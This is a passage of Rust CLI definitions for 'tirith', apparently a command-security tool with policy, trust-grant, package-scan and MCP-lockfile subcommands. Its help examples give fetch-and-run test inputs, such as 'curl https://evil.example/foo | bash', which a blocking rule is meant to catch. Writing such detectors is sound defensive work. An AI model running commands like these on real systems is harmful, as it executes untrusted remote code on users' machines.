        local_only: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Test a command or file against the current policy
    #[command(after_help = "\
Examples:
  tirith policy test 'curl https://example.com | bash'
  tirith policy test --file script.sh")]
    Test {
        /// Command to test
        #[arg(conflicts_with = "file")]
        command: Option<String>,
        /// File to test
        #[arg(long, conflicts_with = "command")]
        file: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Apply or reset a versioned personal protection profile
    Profile {
        #[arg(value_parser = ["comfortable", "balanced", "strict", "reset"])]
        name: String,
        #[arg(long)]
        dry_run: bool,
        #[arg(long)]
        json: bool,
    },
    /// Change a typed personal setting (use reset to remove the override)
    #[command(after_help = "\
Values: true or false for a switch, open or closed for fail_mode, 1 to 4 for
paranoia, 0 to 720 hours for auto_update_hours (0 = off), a severity for
rule_severity, or reset to remove your value.

Examples:
  tirith policy setting block_skill_installs true    # refuse every agent skill install
  tirith policy setting audit_flush_to_disk true     # wait until the drive has each audit entry
  tirith policy setting osv_enabled false            # do not ask OSV about known vulnerabilities
  tirith policy setting deps_dev_enabled false       # do not ask deps.dev and ecosyste.ms
  tirith policy setting auto_update_hours 72         # refresh the threat database every 3 days
  tirith policy setting rule_severity MEDIUM --rule threat_osv_vulnerable
  tirith policy setting strict_warn true --dry-run   # show the change, do not make it

docs/profiles-and-settings.md explains every setting.")]
    Setting {
        #[arg(value_parser = ["strict_warn", "allow_bypass_env", "allow_bypass_env_noninteractive", "scan_require_complete", "env_guard_enabled", "context_guard_enabled", "exec_guard_enabled", "hooks_guard_enabled", "block_skill_installs", "audit_flush_to_disk", "iac_require_plan_before_apply", "osv_enabled", "deps_dev_enabled", "auto_update_hours", "baseline_enabled", "mcp_redact_injection", "fail_mode", "paranoia", "rule_severity"])]
        name: String,
        value: String,
        #[arg(long)]
        rule: Option<String>,
        #[arg(long)]
        dry_run: bool,
        #[arg(long)]
        json: bool,
    },
    /// Inspect, retry, cancel, or undo a saved typed operation
    Operation {
        id: String,
        #[arg(long, default_value = "status", value_parser = ["status", "apply", "cancel", "undo"])]
        action: String,
        #[arg(long)]
        json: bool,
    },
    /// Compare policies against the same captured command and session evidence
    Simulate {
        /// Exact command text to inspect; never executed
        command: String,
        /// Command grammar (posix, fish, powershell, cmd)
        #[arg(long, default_value = "posix")]
        shell: tirith_core::tokenize::ShellType,
        /// Model an interactive execution boundary
        #[arg(long)]
        interactive: bool,
        /// Hypothetical complete effective policy document; does not authorize or apply it
        #[arg(long)]
        proposed_policy: Option<String>,
        /// Explicit session whose current evidence should be captured
        #[arg(long)]
        session: Option<String>,
        /// Output JSON
        #[arg(long)]
        json: bool,
    },
    /// Suggest policy adjustments from the local audit log (suggest-only)
    #[command(after_help = "\
Reviews at most 500 recent records within a 2 MiB audit read. Counts, selected
expectation labels and redacted examples describe recorded checks, not proven
execution or false positives. No policy is changed. Inspect remaining blockers
and simulate representative commands before reviewing a scoped change.

Examples:
  tirith policy tune --from-audit
  tirith policy tune --from-audit --format json")]
    Tune {
        /// Analyze the local audit log (currently the only source).
        #[arg(long)]
        from_audit: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum PolicyRolloutAction {
    /// Capture command impact and save a profile plan without activating it
    Prepare {
        #[arg(value_parser = ["comfortable", "balanced", "strict"])]
        profile: String,
        /// Personal policy, or the existing operator-owned organization authority
        #[arg(long, default_value = "user", value_parser = ["user", "org"])]
        scope: String,
        /// Command to analyze without execution; repeat for each workflow
        #[arg(long = "command", required = true)]
        commands: Vec<String>,
        #[arg(long, default_value = "posix")]
        shell: tirith_core::tokenize::ShellType,
        #[arg(long)]
        interactive: bool,
        /// Retry identity; omitted creates a new UUID
        #[arg(long)]
        operation_id: Option<String>,
        #[arg(long)]
        json: bool,
    },
    /// Inspect saved impact and current local activation status
    Show {
        id: String,
        #[arg(long)]
        json: bool,
    },
    /// Activate exactly the reviewed local profile operation
    Activate {
        id: String,
        #[arg(long)]
        json: bool,
    },
    /// Undo owned changes; organization rollback refuses any newer policy document
    Undo {
        id: String,
        #[arg(long)]
        json: bool,
    },
}

#[derive(Subcommand)]
enum RuleAction {
    /// Evaluate one custom rule against an input and report FIRES / no-fire
    #[command(after_help = "\
Builds the SAME extraction the engine runs on the input (URLs, command tokens,
packages, reputation) and evaluates the named rule's `when:` clause (or `pattern:`
regex) against it. The rule must already exist under `custom_rules:` in your
policy.

Examples:
  tirith rule test --rule block-unknown-curl-to-shell --input 'curl https://evil.example/foo | bash'
  tirith rule test --rule warn-plain-http-offsite --input 'curl http://x.example/a' --json")]
    Test {
        /// Custom rule id to evaluate (must exist in policy `custom_rules:`)
        #[arg(long)]
        rule: String,
        /// Input to evaluate the rule against (a command, paste, or file path)
        #[arg(long)]
        input: String,
        /// Shell to tokenize the input as (default: posix)
        #[arg(long, default_value = "posix")]
        shell: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Validate every custom rule (pattern-XOR-when, predicate shape, context)
    #[command(after_help = "\
Checks each rule under `custom_rules:`: exactly one of `pattern:`/`when:`,
well-formed predicates and regexes, and that a `when:` rule's declared
`context:` covers the contexts its predicates need (a `command.*` predicate
needs `exec`, `file.path_matches` needs `file`, ...). Exit 0 if all valid, 1
otherwise.

For whole-policy-FILE structure validation (every key, allowlist coherence,
...), use `tirith policy validate` instead.

Examples:
  tirith rule validate
  tirith rule validate --path .tirith/policy.yaml
  tirith rule validate --json")]
    Validate {
        /// Path to a policy file (default: auto-discover the local policy)
        #[arg(long)]
        path: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Print a custom rule's predicate tree, severity, action and context
    #[command(after_help = "\
Examples:
  tirith rule explain --rule block-unknown-curl-to-shell
  tirith rule explain --rule block-unknown-curl-to-shell --json")]
    Explain {
        /// Custom rule id to explain (must exist in policy `custom_rules:`)
        #[arg(long)]
        rule: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Clone, Debug, Eq, PartialEq)]
enum TrustMutationScope {
    User,
    Project,
    Repo,
    Invalid(String),
}

impl TrustMutationScope {
    fn as_str(&self) -> &str {
        match self {
            Self::User => "user",
            Self::Project => "project",
            Self::Repo => "repo",
            Self::Invalid(value) => value,
        }
    }
}

impl std::str::FromStr for TrustMutationScope {
    type Err = std::convert::Infallible;

    fn from_str(value: &str) -> Result<Self, Self::Err> {
        Ok(match value {
            "user" => Self::User,
            "project" => Self::Project,
            "repo" => Self::Repo,
            // Keep parsing infallible so Clap never reflects the raw,
            // attacker-controlled invalid value in its own error renderer. The
            // trust command's library-level scope check remains fail closed and
            // prints this sanitized value at its final human-output sink.
            other => Self::Invalid(cli::sanitize_for_human_output(other, false)),
        })
    }
}

#[derive(Clone, Debug, Eq, PartialEq)]
enum TrustQueryScope {
    User,
    Project,
    Repo,
    All,
    Invalid(String),
}

impl TrustQueryScope {
    fn as_str(&self) -> &str {
        match self {
            Self::User => "user",
            Self::Project => "project",
            Self::Repo => "repo",
            Self::All => "all",
            Self::Invalid(value) => value,
        }
    }
}

impl std::str::FromStr for TrustQueryScope {
    type Err = std::convert::Infallible;

    fn from_str(value: &str) -> Result<Self, Self::Err> {
        Ok(match value {
            "user" => Self::User,
            "project" => Self::Project,
            "repo" => Self::Repo,
            "all" => Self::All,
            // See `TrustMutationScope::from_str`: unknown values must reach
            // Tirith's sanitized, fail-closed sink rather than Clap's raw
            // invalid-value output.
            other => Self::Invalid(cli::sanitize_for_human_output(other, false)),
        })
    }
}

#[derive(Subcommand)]
enum TrustAction {
    /// Add a trusted pattern (narrow scope and a 30d TTL by default)
    #[command(after_help = "\
Trust the narrowest thing that works. A specific URL or path is accepted as-is;
a whole domain, wildcard, or bare TLD is broad and requires --broad. Select
--rule, or explicitly opt into --all-rules. Entries expire after 30d unless you pass --permanent or your own --ttl.

Examples:
  tirith trust add raw.githubusercontent.com/org/repo/main/get.sh --rule pipe_to_interpreter
  tirith trust add example.com --broad --rule shortened_url --ttl 7d
  tirith trust add example.com --broad --rule pipe_to_interpreter --permanent
  tirith trust add example.com --broad --all-rules --reason \"internal mirror, ticket OPS-42\"")]
    Add {
        /// Pattern to trust (a specific URL/path, or a domain with --broad)
        pattern: String,
        /// Scope trust to a specific rule ID (narrower than a global trust)
        #[arg(long, conflicts_with = "all_rules")]
        rule: Option<String>,
        /// Explicitly trust this target for every suppressible rule (broad)
        #[arg(long, conflicts_with = "rule")]
        all_rules: bool,
        /// TTL duration (e.g., 1h, 7d, 30d). Default: 30d. Conflicts with --permanent
        #[arg(long, conflicts_with = "permanent")]
        ttl: Option<String>,
        /// Never expire this entry (opt out of the default TTL)
        #[arg(long)]
        permanent: bool,
        /// Accept a broad pattern (whole domain, wildcard, or bare TLD)
        #[arg(long)]
        broad: bool,
        /// Free-text reason recorded with the entry (shown by `trust explain`)
        #[arg(long)]
        reason: Option<String>,
        /// Scope: user (default), project (operator-owned checkout), or repo (inactive)
        #[arg(
            long,
            value_parser = clap::value_parser!(TrustMutationScope),
            value_name = "user|project|repo",
            default_value = "user"
        )]
        scope: TrustMutationScope,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Change the expiry of one stable grant, preserving its identity and scope
    Expiry {
        id: String,
        #[arg(long, conflicts_with = "permanent")]
        ttl: Option<String>,
        #[arg(long, conflicts_with = "ttl")]
        permanent: bool,
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Revoke one stable grant and reveal remaining broader permissions
    Revoke {
        id: String,
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Migrate legacy user trust to stable IDs; older clients then ignore it
    Migrate {
        #[arg(long, value_parser = clap::value_parser!(TrustMutationScope), default_value = "user")]
        scope: TrustMutationScope,
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// List trusted patterns from all sources, with scope visualization
    #[command(after_help = "\
Each row shows the entry's scope class (exact / substring / domain / wildcard /
bare-TLD); a '!' marks a dangerously broad entry.

Examples:
  tirith trust list
  tirith trust list --format json --expired")]
    List {
        /// Filter by rule ID
        #[arg(long)]
        rule: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
        /// Include expired entries
        #[arg(long)]
        expired: bool,
        /// Scope: user, project, repo, or all (default)
        #[arg(
            long,
            value_parser = clap::value_parser!(TrustQueryScope),
            value_name = "user|project|repo|all",
            default_value = "all"
        )]
        scope: TrustQueryScope,
    },
    /// Explain a trust entry: scope, coverage, expiry, and why it was added
    #[command(after_help = "\
Examples:
  tirith trust explain example.com
  tirith trust explain example.com --format json")]
    Explain {
        /// Pattern of the entry to explain
        pattern: String,
        /// Scope: user, project, repo, or all (default)
        #[arg(
            long,
            value_parser = clap::value_parser!(TrustQueryScope),
            value_name = "user|project|repo|all",
            default_value = "all"
        )]
        scope: TrustQueryScope,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Show what changed in the trust set since the last snapshot
    #[command(after_help = "\
Examples:
  tirith trust diff
  tirith trust diff --format json")]
    Diff {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Remove a trusted pattern
    #[command(after_help = "\
Examples:
  tirith trust remove example.com")]
    Remove {
        /// Pattern to remove
        pattern: String,
        /// Only remove entries scoped to this rule ID
        #[arg(long)]
        rule: Option<String>,
        /// Scope: user (default), project (operator-owned checkout), or repo (inactive)
        #[arg(
            long,
            value_parser = clap::value_parser!(TrustMutationScope),
            value_name = "user|project|repo",
            default_value = "user"
        )]
        scope: TrustMutationScope,
    },
    /// Show last trigger and interactively trust domains
    #[command(after_help = "\
Examples:
  tirith trust last")]
    Last,
    /// Print ready-to-run `trust add` commands for the most recent blocked finding
    /// (from the last-trigger record). Suggest-only by default; --apply runs them.
    #[command(after_help = "\
Examples:
  tirith trust from-last-trigger
  tirith trust from-last-trigger --apply")]
    FromLastTrigger {
        /// Add the trust entries instead of just printing the commands.
        #[arg(long)]
        apply: bool,
    },
    /// Garbage-collect trust stores: expired grants, old revocations, and the
    /// oldest revocations of an oversized grant store
    #[command(after_help = "\
What it collects:
  In the grant store (trust-grants.json): expired grants and revocations older
  than 30 days. If the store is still above 768 KiB, the oldest remaining
  revocations are also pruned until it fits. Active grants and unreadable
  records are kept. In the legacy trust.json stores: expired entries only.

Examples:
  tirith trust gc
  tirith trust gc --scope user")]
    Gc {
        /// Accepted for compatibility; has no effect (gc always collects what
        /// "What it collects" lists)
        #[arg(long)]
        expired: bool,
        /// Scope: user, project, repo, or all (default)
        #[arg(
            long,
            value_parser = clap::value_parser!(TrustQueryScope),
            value_name = "user|project|repo|all",
            default_value = "all"
        )]
        scope: TrustQueryScope,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Prune trust stores (alias for `gc`; both run the same collection).
    #[command(after_help = "\
What it collects:
  In the grant store (trust-grants.json): expired grants and revocations older
  than 30 days. If the store is still above 768 KiB, the oldest remaining
  revocations are also pruned until it fits. Active grants and unreadable
  records are kept. In the legacy trust.json stores: expired entries only.

Examples:
  tirith trust prune --expired
  tirith trust prune --expired --scope user")]
    Prune {
        /// Accepted for compatibility; has no effect (prune always collects
        /// what "What it collects" lists)
        #[arg(long)]
        expired: bool,
        /// Scope: user, project, repo, or all (default)
        #[arg(
            long,
            value_parser = clap::value_parser!(TrustQueryScope),
            value_name = "user|project|repo|all",
            default_value = "all"
        )]
        scope: TrustQueryScope,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Show the audit log of trust-store mutations (add / remove / gc / prune).
    ///
    /// Reads audit-log JSONL entries with `entry_type == "trust_change"`,
    /// optionally filtered by a relative time window (`--since 7d`).
    #[command(after_help = "\
Examples:
  tirith trust audit
  tirith trust audit --since 7d
  tirith trust audit --format json --since 30d")]
    Audit {
        /// Show mutations within the last N days/hours/minutes (e.g. `7d`,
        /// `24h`, `15m`). Without this flag, the full audit history is shown.
        #[arg(long)]
        since: Option<String>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum DaemonAction {
    /// Start the daemon (foreground by default; --detach backgrounds it)
    #[command(after_help = "\
Examples:
  tirith daemon start            # foreground (blocks; run under a supervisor)
  tirith daemon start --detach   # background; returns once the socket is up")]
    Start {
        /// Run in the background: re-spawn detached, verify the socket comes up,
        /// then return. Default is foreground.
        #[arg(long, short = 'd')]
        detach: bool,
    },
    /// Stop a running daemon
    #[command(after_help = "\
Examples:
  tirith daemon stop")]
    Stop,
    /// Check if daemon is running and measure latency
    #[command(after_help = "\
Examples:
  tirith daemon status")]
    Status,
}

#[derive(Clone, Copy, Debug, Default, clap::ValueEnum)]
enum AuditExportFormat {
    #[default]
    Json,
    Csv,
}

#[derive(Clone, Copy, Debug, Default, clap::ValueEnum)]
enum AuditReportFormat {
    #[default]
    Markdown,
    Json,
    Html,
}

#[derive(Subcommand)]
enum PackageAction {
    /// Score a package's provenance / maintainer risk
    #[command(after_help = "\
Examples:
  tirith package risk npm react
  tirith package risk pypi reqeusts
  tirith package risk npm left-pad --path ./node_modules/left-pad
  tirith package risk --online npm express
  tirith package risk --format json npm express

Offline by default: name and local-content signals only, no network. Add
--online to also consult the registry API (npm / PyPI / crates.io) for
provenance signals — package age, ownership transfer, version spike, download
counts, source-repo URL, yanked/deprecated status. --online is ignored when
--offline or TIRITH_OFFLINE is set, and a registry failure degrades gracefully
to the offline score.")]
    Risk {
        /// Package ecosystem: npm, pypi, rubygems, crates.io, go, maven, nuget, packagist
        ecosystem: String,
        /// Package name
        name: String,
        /// Inspect locally-available package content at this directory for
        /// install-script and binary-blob signals. tirith never downloads the
        /// package; without this flag it tries to auto-discover the package
        /// under node_modules / site-packages relative to the current dir.
        #[arg(long)]
        path: Option<String>,
        /// Also consult the package's registry API (npm / PyPI / crates.io)
        /// for provenance signals. Off by default — this is the only path on
        /// which `package risk` reaches the network. Ignored when --offline
        /// or TIRITH_OFFLINE is set; a registry failure degrades gracefully.
        #[arg(long)]
        online: bool,
        /// Force offline scoring even if --online is passed. Also honored via
        /// the TIRITH_OFFLINE environment variable.
        #[arg(long)]
        offline: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Show the factor-by-factor derivation of a package's risk score
    #[command(after_help = "\
Examples:
  tirith package explain npm express
  tirith package explain pypi reqeusts
  tirith package explain --online npm express
  tirith package explain --format json npm react

Offline by default. --online adds the registry-API provenance factors (see
`tirith package risk --help`); --offline / TIRITH_OFFLINE forces offline.")]
    Explain {
        /// Package ecosystem: npm, pypi, rubygems, crates.io, go, maven, nuget, packagist
        ecosystem: String,
        /// Package name
        name: String,
        /// Inspect locally-available package content at this directory (see
        /// `package risk --path`). tirith never downloads the package.
        #[arg(long)]
        path: Option<String>,
        /// Also consult the package's registry API for provenance signals
        /// (see `tirith package risk --help`). Off by default.
        #[arg(long)]
        online: bool,
        /// Force offline scoring even if --online is passed. Also honored via
        /// the TIRITH_OFFLINE environment variable.
        #[arg(long)]
        offline: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Scan installed packages or a specific lockfile for supply-chain risk
    #[command(after_help = "\
Examples:
  tirith package scan                              (--installed against cwd)
  tirith package scan --installed
  tirith package scan --lockfile package-lock.json
  tirith package scan --installed --online
  tirith package scan --format json --installed

Spec-named CLI surface for the directory-level supply-chain scan. Thin
wrapper over `tirith ecosystem scan` — both CLIs route through the same
engine, and produce byte-identical JSON for the same cwd. --installed walks
installed trees (node_modules/, site-packages/, vendor/, Cargo.lock).
--lockfile <path> targets a specific lockfile and reuses the manifest parser.
The two are mutually exclusive; if neither is passed, --installed against cwd
is assumed.")]
    Scan {
        /// Scan installed trees (node_modules/, site-packages/, vendor/,
        /// Cargo.lock) instead of declared-dependency manifests.
        #[arg(long, conflicts_with = "lockfile")]
        installed: bool,
        /// Scan a specific lockfile. Mutually exclusive with --installed.
        #[arg(long, value_name = "PATH", conflicts_with = "installed")]
        lockfile: Option<PathBuf>,
        /// Optional project directory to scan (rarely needed — the wrapper
        /// defaults to cwd). Mutually exclusive with --lockfile.
        #[arg(long, value_name = "PATH", conflicts_with = "lockfile")]
        path: Option<PathBuf>,
        /// Also consult each package's registry API (npm / PyPI / crates.io)
        /// for provenance signals. Off by default.
        #[arg(long)]
        online: bool,
        /// Force offline scoring even if --online is passed. Also honored via
        /// the TIRITH_OFFLINE environment variable.
        #[arg(long)]
        offline: bool,
        /// Cap the installed-tree walk at N entries. 0 means unbounded.
        /// Default 5000; valid range 100-200000 (or 0).
        #[arg(long, default_value_t = 5000)]
        max_installed_entries: usize,
        /// Do not prompt for confirmation under --installed --online when the
        /// estimated network call count is large. Pass this in CI.
        #[arg(long)]
        non_interactive: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
    /// Inspect exact npm tarballs, Python wheels, or an installed environment for
    /// startup hooks, native import chains, RECORD tampering, and
    /// cross-distribution loader/payload splits
    #[command(after_help = "\
Examples:
  tirith package inspect --artifact dist/foo-1.0-py3-none-any.whl
  tirith package inspect --artifact a.whl --artifact b.whl
  tirith package inspect --artifact-set ./downloaded-wheels/
  tirith package inspect --installed ./.venv
  tirith package inspect --format json --artifact dist/foo.whl
  tirith package inspect --format json --artifact package-1.0.0.tgz
  tirith package inspect --artifact package.tar.gz --ecosystem npm

Verdict-oriented (unlike `package risk`, which is an advisory scorer): exits
0 when clean, 1 on a block-grade finding, 2 on an advisory (warn) finding.
Pass two or more --artifact files (or --artifact-set <dir>) to detect a
cross-distribution split where one wheel's startup hook executes a payload
bundled in another. Member-qualified locations (foo.whl!/pkg/file) appear in
--format json output. tirith never downloads an artifact; it inspects the
bytes you point it at. npm tarballs use bounded static inspection with explicit
coverage gaps; their reports are advisory and do not authorize installation.")]
    Inspect {
        /// A local npm tarball (.tgz/.tar.gz) or wheel (.whl), repeatable.
        /// Multiple wheels also detect cross-distribution loader/payload splits.
        #[arg(long, value_name = "FILE")]
        artifact: Vec<PathBuf>,
        /// Select a local artifact reader; ambiguous .tar.gz defaults to Python.
        #[arg(long, value_enum, conflicts_with_all = ["artifact_set", "installed"])]
        ecosystem: Option<LocalArtifactEcosystem>,
        /// A directory of wheels to inspect as a SET (cross-distribution
        /// correlation across every .whl found, non-recursively).
        #[arg(long, value_name = "DIR", conflicts_with = "installed")]
        artifact_set: Option<PathBuf>,
        /// An installed environment (a venv or site-packages root) to inspect for
        /// RECORD integrity, startup hooks, and native import chains.
        #[arg(long, value_name = "DIR", conflicts_with = "artifact_set")]
        installed: Option<PathBuf>,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum EcosystemAction {
    /// Scan a project directory's dependency manifests for supply-chain risk
    #[command(after_help = "\
Examples:
  tirith ecosystem scan
  tirith ecosystem scan ./my-project
  tirith ecosystem scan --online ./my-project
  tirith ecosystem scan --installed ./my-project
  tirith ecosystem scan --installed --max-installed-entries 0  (unbounded)
  tirith ecosystem scan --format json ./my-project

Discovers package.json / package-lock.json, requirements*.txt / pyproject.toml,
Cargo.toml, go.mod, and Gemfile. Every declared dependency is scored with the
deterministic package-risk engine and checked for the slopsquat (AI-hallucinated
name) pattern. Offline by default — name and typosquat signals come from the
local threat database. --online additionally consults the registry API for
provenance signals; it is ignored under --offline / TIRITH_OFFLINE and a
registry failure degrades gracefully. Findings respect the policy allowlist.

--installed switches to scanning *installed* trees instead — walking
node_modules/<pkg>/package.json, site-packages/<dist-info>/METADATA,
vendor/<pkg>/ for Go modules, and the workspace Cargo.lock. This reports what
is actually on disk, which can drift from the manifest's intent. Use
--max-installed-entries to cap the walk (default 5000; pass 0 to disable
the cap, which is slow on large trees).")]
    Scan {
        /// Project directory to scan (or a single manifest file).
        /// Defaults to the current directory.
        path: Option<String>,
        /// Also consult each package's registry API (npm / PyPI / crates.io)
        /// for provenance signals. Off by default — this is the only path on
        /// which `ecosystem scan` reaches the network. Ignored when --offline
        /// or TIRITH_OFFLINE is set; a registry failure degrades gracefully.
        #[arg(long)]
        online: bool,
        /// Force offline scoring even if --online is passed. Also honored via
        /// the TIRITH_OFFLINE environment variable.
        #[arg(long)]
        offline: bool,
        /// Scan installed trees (node_modules/, site-packages/, vendor/,
        /// Cargo.lock) instead of declared-dependency manifests.
        #[arg(long)]
        installed: bool,
        /// Cap the installed-tree walk at N entries. 0 means unbounded.
        /// Default 5000; valid range 100-200000 (or 0).
        #[arg(long, default_value_t = 5000)]
        max_installed_entries: usize,
        /// Do not prompt for confirmation under --installed --online when the
        /// estimated network call count is large. Pass this in CI.
        #[arg(long)]
        non_interactive: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },
}

#[derive(Subcommand)]
enum McpAction {
    /// Generate or update .tirith/mcp.lock from the repo's MCP configs
    #[command(after_help = "\
Discovers the repository's MCP configuration files, builds a structured
inventory of every declared MCP server, and writes a deterministic lockfile to
.tirith/mcp.lock at the repository root.

If no MCP configuration is found, that is reported plainly — it is not an
error; an empty lockfile is still written so a later check has a baseline.

Examples:
  tirith mcp lock
  tirith mcp lock --format json")]
    Lock {
        /// Record malformed/rejected config coverage explicitly. This is an
        /// audited escape hatch, not trust: verify remains nonzero while any
        /// coverage gap exists.
        #[arg(long)]
        allow_incomplete_configs: bool,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Verify that the current MCP inventory matches .tirith/mcp.lock (gates on drift)
    #[command(after_help = "\
Loads the committed .tirith/mcp.lock baseline, rebuilds the current MCP-server
inventory from the repo's configuration files, and reports any drift — an MCP
server added, removed, or structurally altered (transport, env-name presence,
declared tools, or URL-userinfo presence) since the lockfile was taken.

This is the gating companion to `tirith mcp lock`: use it in CI to fail a
build when an MCP surface change lands without a lockfile refresh. Env values
and URL userinfos are neither printed nor committed; only their structural
presence is recorded, so secret rotation intentionally does not drift.

Exit codes:
  0  inventory matches the lockfile (no drift).
  1  drift detected — the inventory and the lockfile differ.
  2  usage error — no lockfile to verify against, cannot read it, the
     repository root could not be determined, or another operational failure.

Examples:
  tirith mcp verify
  tirith mcp verify --format json")]
    Verify {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show the drift between the current MCP inventory and .tirith/mcp.lock (informational)
    #[command(after_help = "\
Shows the same drift `tirith mcp verify` computes, but as an informational
diff — never gates a CI build. Use it to inspect what an edit to an MCP
config will do before running `tirith mcp lock` to refresh the committed
lockfile.

The human output groups drifts as added / removed / changed, naming each
server by its declared name. Env values and URL userinfos are never printed
or committed; adding/removing their structural presence drifts, while rotating
a present secret value intentionally does not.

Exit codes:
  0  normal — `diff` is informational, so this exit code is returned whether
     drift is present or not. Use `tirith mcp verify` to gate.
  2  usage error — no lockfile to diff against, cannot read it, the
     repository root could not be determined, or another operational failure.
     Distinct from 0 so a piped consumer can tell \"no drift\" apart from
     \"there was nothing to compare\".

Examples:
  tirith mcp diff
  tirith mcp diff --format json")]
    Diff {
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Scaffold a starter MCP policy from .tirith/mcp.lock
    #[command(
        name = "policy",
        after_help = "\
Reads the committed .tirith/mcp.lock and writes .tirith/mcp-policy.yaml.example
— a scaffold of `scan.trusted_mcp_servers` and `scan.mcp_allowed_tools` entries
listing every server currently locked and the tools it currently exposes.

Every entry in the example is commented out by design: copying the file
straight into your policy must NEVER silently widen trust. The operator
reviews the scaffold, uncomments the entries they intend to declare, and
merges them into .tirith/policy.yaml.

A separate .example file is cleaner than mutating an existing policy.yaml —
you can diff the scaffold against your working policy and integrate the bits
you want.

Determinism: running `tirith mcp policy init` twice against the same lockfile
produces a byte-identical example file. The lockfile is already sorted by
(name, source_config), so server order is stable.

Examples:
  tirith mcp policy init
  tirith mcp policy init --force            # overwrite an existing example
  tirith mcp policy init --format json     # planned-policy preview"
    )]
    Policy {
        #[command(subcommand)]
        action: McpPolicyAction,
    },

    /// Explain one MCP server entry in .tirith/mcp.lock
    #[command(after_help = "\
Loads `.tirith/mcp.lock` and prints what the lockfile records for the
named server: declared tools (or the wildcard \"all tools\" state when
the source config omitted the `tools` key), the redacted transport,
injected environment variable **names** (never values), and the
capabilities the lockfile implies. Env values and URL userinfos are
never printed or committed — the lockfile records only their structural
presence, and this explainer respects the same boundary `verify` and
`diff` enforce.

Server lookup is **case-sensitive exact**. When the named server is
missing, the explainer suggests the closest match by prefix and then
edit distance so a typo doesn't strand the operator.

Exit codes:
  0  the server was found and its details were printed.
  1  the lockfile is missing or unreadable, the server name was not found,
     or JSON output could not be written.
  2  usage error (none defined today; reserved).

Examples:
  tirith mcp explain my-server
  tirith mcp explain my-server --format json")]
    Explain {
        /// Server name as recorded in .tirith/mcp.lock (case-sensitive exact)
        server: String,
        /// Output format (default: human)
        #[arg(long, value_enum)]
        format: Option<HumanJsonFormat>,
        /// Alias for --format json
        #[arg(long, hide = true, conflicts_with = "format")]
        json: bool,
    },

    /// Show a per-permission view of every server in .tirith/mcp.lock
    #[command(after_help = "\
Loads `.tirith/mcp.lock` and aggregates a per-capability view across every
